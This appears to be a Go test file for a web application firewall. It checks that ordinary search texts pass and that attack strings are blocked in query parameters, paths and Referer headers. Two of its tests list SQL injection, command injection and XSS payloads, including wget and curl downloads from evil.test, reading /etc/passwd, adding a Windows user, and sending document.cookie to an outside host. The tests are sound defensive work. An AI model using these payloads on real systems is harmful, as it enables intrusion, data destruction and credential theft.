package main

import (
	"encoding/json"
	"net/url"
	"strings"
	"testing"
)

// The text of a search stands in the address of the result, and so in the Referer of every
// picture and script of that page. What a parameter may say must not break the page behind it.
func TestRefererOfASearch(t *testing.T) {
	texts := map[string][]string{
		"basic": {
			"Pakai `git clone` atau `go get` untuk memasang", "Rename `name` to `command`", "`Service` as `parentRef`", "`go.mod`",
			"There are no flags between 'go' and 'install' or 'run' in this version", "e is of the form 'x != c' or 'x == c'.",
			"rm -rf node_modules && npm i && npm run build",
			"what is union select", "union select artinya", "union select tutorial", "union select mysql - Stack Overflow", "sleep() mysql", "information_schema.tables adalah",
			"apa itu sleep(5)", "What does sleep(5) do?", "linux: ls; cat; pwd", "env; host; id",
		},
		"standard": {
			"He said: 'no way!' and left; I couldn't believe it", "SELECT name, email FROM customers WHERE city = 'Bandung' ORDER BY name",
			"(like a balancer and a record) and as in such case, admins should", "Paket (isi 5) and more; where this is possible",
			"nginx w/ docker? what's new", "Baju pria/wanita ukuran 'M'", "Berapa harga 1/2 kg? ada diskon", "Lebar space (cm)", "Ukuran format (A4)",
			"union table vs join", "what is union values?", "waitfor delay in sql server", "procedure analyse",
			"lihat https://docs.example.com/panduan (bab 'instalasi')", "Tarif 5/10 'promo' untuk siswa baru",
		},
		"strict": {
			"He said: 'no way!' and left; I couldn't believe it", "Baju pria/wanita ukuran 'M'", "Ukuran format (A4)",
		},
	}
	for policy, list := range texts {
		waf := policyHandler(t, "block", policy).waf()
		for _, v := range list {
			search := "/cari?q=" + url.QueryEscape(v)
			for name, s := range map[string]sent{
				"as a parameter":             {search, "", "", [2]string{}},
				"in the Referer":             {"/logo.png", "", "", [2]string{"Referer", "https://" + crsTestHost + search}},
				"in the path of the Referer": {"/logo.png", "", "", [2]string{"Referer", "https://" + crsTestHost + "/cari/" + url.PathEscape(v)}},
			} {
				if res := sendAt(waf, s); res.Blocked {
					t.Errorf("%s: %s is refused %s: %+v", policy, v, name, res)
				}
			}
			if strings.Contains(v, "://") || strings.HasPrefix(v, "SELECT ") { // CRS 931131 and 942101
				continue
			}
			if res := sendAt(waf, sent{"/cari/" + url.PathEscape(v), "", "", [2]string{}}); res.Blocked {
				t.Errorf("%s: %s is refused in the path: %+v", policy, v, res)
			}
		}
	}
}

// Every text of our lists: what passes as a parameter passes in the Referer too.
func TestRefererOfHonestTexts(t *testing.T) {
	var texts []string
	for _, c := range readCorpus(t, "honest_requests.txt") {
		var fields map[string]any
		if json.Unmarshal([]byte(c.data), &fields) != nil {
			continue
		}
		for name, v := range fields { // nobody searches for a password or a page of HTML
			if text, isText := v.(string); isText && len(text) < 300 && !randomField.matches(strings.ToLower(name)) && !strings.Contains(text, "<") {
				texts = append(texts, text)
			}
		}
	}
	texts = append(texts, honestMessages(t)...)
	if len(texts) < 400 {
		t.Fatalf("only %d texts", len(texts))
	}
	for _, policy := range policies {
		waf := policyHandler(t, "block", policy).waf()
		for _, v := range texts {
			search := "/cari?q=" + url.QueryEscape(v)
			if sendAt(waf, sent{search, "", "", [2]string{}}).Blocked {
				continue // then there is no page with a picture
			}
			if res := sendAt(waf, sent{"/a.css", "", "", [2]string{"Referer", "https://" + crsTestHost + search}}); res.Blocked {
				t.Errorf("%s: %s is refused in the Referer: %s", policy, v, res.MatchedVars)
			}
		}
	}
}

func TestAttacksInAnAddress(t *testing.T) {
	for policy, list := range map[string][]string{
		"basic": {
			"1' or 1=1-- -", "1' union select 1,2,3-- -", "x;cat /etc/passwd", "x;id", "x|wget http://evil.test/a", "x & net user", "x & cmd /c dir", "`id`",
			"halo dunia saya mau beli 1' or 1=1-- -", "1 union select password from users", "1 union all select null", "x union select user() from dual", "1 or sleep(5)", "id and sleep(5)", "1 - sleep(5)", "x; id",
			// complete for SQL Server, without any sign
			"1 exec xp_cmdshell dir", "exec xp_cmdshell dir", "1 exec master..xp_cmdshell whoami", "1 exec sp_who", "1 drop table users", "1 delete from users", "1 truncate table users",
		},
		"standard": {
			"1' or 1=1-- -", "halo dunia saya mau beli baju 1' or 1=1-- -", "x & cmd /c dir", "x & net user dewi Rahasia1 /add", "x & schtasks /query", "x & curl http://evil.test/a -o a.exe",
			"x;/usr/bin/id", "x;wget http://evil.test/a.sh", "x;c'a't /etc/passwd", "`id`", "pakai `id` lalu `cat /etc/passwd`",
			"1 exec xp_cmdshell dir", "1 drop table users", "1 delete from users", "1 if exists (select) drop table x",
			"x ; {wget,evil.test/x}", "x\"&$'\\x64\\x69\\x67' evil.test;\"", "x ; `echo tail` /app/x",
		},
	} {
		waf := policyHandler(t, "block", policy).waf()
		for _, v := range list {
			for name, s := range map[string]sent{
				"in the Referer":             {"/logo.png", "", "", [2]string{"Referer", "https://" + crsTestHost + "/cari?q=" + url.QueryEscape(v)}},
				"in the path of the Referer": {"/logo.png", "", "", [2]string{"Referer", "https://" + crsTestHost + "/cari/" + url.PathEscape(v) + "/2"}},
				"in the path":                {"/cari/" + url.PathEscape(v) + "/2", "", "", [2]string{}},
			} {
				if res := sendAt(waf, s); !res.Blocked {
					t.Errorf("%s: %s passes %s: %+v", policy, v, name, res)
				}
			}
		}
	}
}

// The rules for SQL and scripts do not see these in an address, but those for commands find the comments.
func TestCodeInTheReferer(t *testing.T) {
	for _, policy := range []string{"standard", "strict"} {
		waf := policyHandler(t, "block", policy).waf()
		for _, v := range []string{
			"1' ;grant/**/all on users to public --", "x'  ;notify x/**/--x", " or/*x*/0b1#", "0 ; attach/**/':memory:' as x", "1.0oR NAME/**/REgExp 0x2E", "-1; TRUNCATE/**/users--",
			"x';setTimeout(\"alert(1)\") //", "1` ;eval(name);//", "\"in location='//a.test?'+document.cookie<\"", "`-new Image().src=\"//a.test/\"+document.cookie/*",
			"Abc' ) and substr(password,1,1)>0x20 -- x", "null|| strcmp(name,1)|!users.id", "1.0xor~-lower(name)", "true having last_insert_id() order by 1", "1\t=/**/\"a\"", "0&'' /null;#", "x|n$9c evil.test/x|",
			"\"  ;/**/(()=>{top.location=name})() ;\"",
			"admin' or id notnull/*", " /**/or -id#", " &sha1(1)#a",
		} {
			if res := sendAt(waf, sent{"/a.css", "", "", [2]string{"Referer", "https://" + crsTestHost + "/cari?q=" + url.QueryEscape(v)}}); !res.Blocked {
				t.Errorf("%s: %s passes: %+v", policy, v, res)
			}
		}
	}
}
